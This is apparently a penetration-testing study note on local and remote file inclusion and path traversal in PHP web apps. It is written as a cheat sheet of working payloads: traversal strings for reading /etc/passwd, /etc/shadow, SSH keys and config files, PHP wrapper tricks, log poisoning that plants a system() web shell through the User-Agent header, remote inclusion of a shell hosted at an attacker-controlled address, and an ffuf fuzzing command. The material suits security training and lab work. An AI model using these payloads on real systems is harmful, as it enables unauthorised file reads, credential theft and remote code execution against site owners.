---
tags: [web]
---
# Local and Remote File Inclusion (LFI / RFI) & Path Traversal

> Making the app read or execute a file *you* choose. Read secrets, escalate to code execution.
> Related: [[Web MOC]] · [[File Upload Attacks]] · [[Reverse and Bind Shells]] · [[Command Injection]]

## The mechanism
An app includes a file based on user input:
```php
include($_GET['page'] . ".php");     // ?page=home  →  include("home.php")
```
If input isn't sanitised, `?page=../../../../etc/passwd%00` makes it read arbitrary files. **LFI** = include a
file already on the server; **RFI** = include a file from a URL you host (needs `allow_url_include=On`, rarer).
**Path traversal** is the read-only cousin (`../` to escape a directory).

## Detect & confirm (LFI)
```
?page=/etc/passwd
?page=../../../../../../etc/passwd
?page=....//....//....//etc/passwd            # bypass naive ../ stripping
?page=..%2f..%2f..%2fetc%2fpasswd             # URL-encoded
?page=/etc/passwd%00                          # null byte (PHP < 5.3.4)
```
Windows targets: `?page=..\..\..\windows\win.ini` or `C:\Windows\System32\drivers\etc\hosts`.

## What to read (LFI loot)
- `/etc/passwd` (users), `/etc/hosts`, `/etc/shadow` (if readable → crack).
- App source & config: `config.php`, `.env`, `wp-config.php`, `web.config`, `settings.py` → **DB creds/secrets**.
- SSH keys: `/home/<user>/.ssh/id_rsa`.
- History: `/home/<user>/.bash_history`, `/root/.bash_history`.
- Process/proc: `/proc/self/environ`, `/proc/self/cmdline`.

### PHP wrappers — read source without execution
```
?page=php://filter/convert.base64-encode/resource=config     # get base64 of config.php source
?page=php://filter/read=string.rot13/resource=index
?page=data://text/plain;base64,<base64 of PHP>               # data wrapper → code exec (if allowed)
?page=expect://id                                            # if expect module loaded → RCE
```
`php://filter` base64-encodes the file so PHP returns the *source* instead of executing it — the way you steal
`config.php` credentials.

## LFI → RCE (the escalations)
1. **Log poisoning** — inject PHP into a log the app will include:
   - Send `User-Agent: <?php system($_GET['c']); ?>`, then `?page=/var/log/apache2/access.log&c=id`.
   - Also `auth.log` via SSH username, mail logs via SMTP.
2. **PHP session files** — put PHP in a session variable, then include `/var/lib/php/sessions/sess_<PHPSESSID>`.
3. **`/proc/self/environ`** — poison via User-Agent (older setups).
4. **File upload + LFI** — upload any file with PHP inside (even a "jpg"), then include its path. → [[File Upload Attacks]]
5. **RFI** — `?page=http://<LHOST>/shell.txt` (host a PHP payload; needs `allow_url_include`).
6. **PHP filter chains** — advanced: turn pure LFI into RCE with no upload (`php_filter_chain_generator`).

## Automate
```bash
ffuf -u 'http://box.htb/?page=FUZZ' -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -fs <size>
# or the classic tool: liffy, kadimus
```

## Pitfalls  #rabbit-hole
- App appends `.php` → use `php://filter` or null byte (old PHP) or a wrapper to break it.
- Read `/etc/shadow` fails (needs root) → don't fixate; grab app configs/SSH keys instead.
- RFI blocked (modern default) → pivot to log poisoning / upload chaining, don't grind RFI.
- Getting the file read but stopping — the goal is usually **creds in a config file** → [[Password Attacks MOC]].
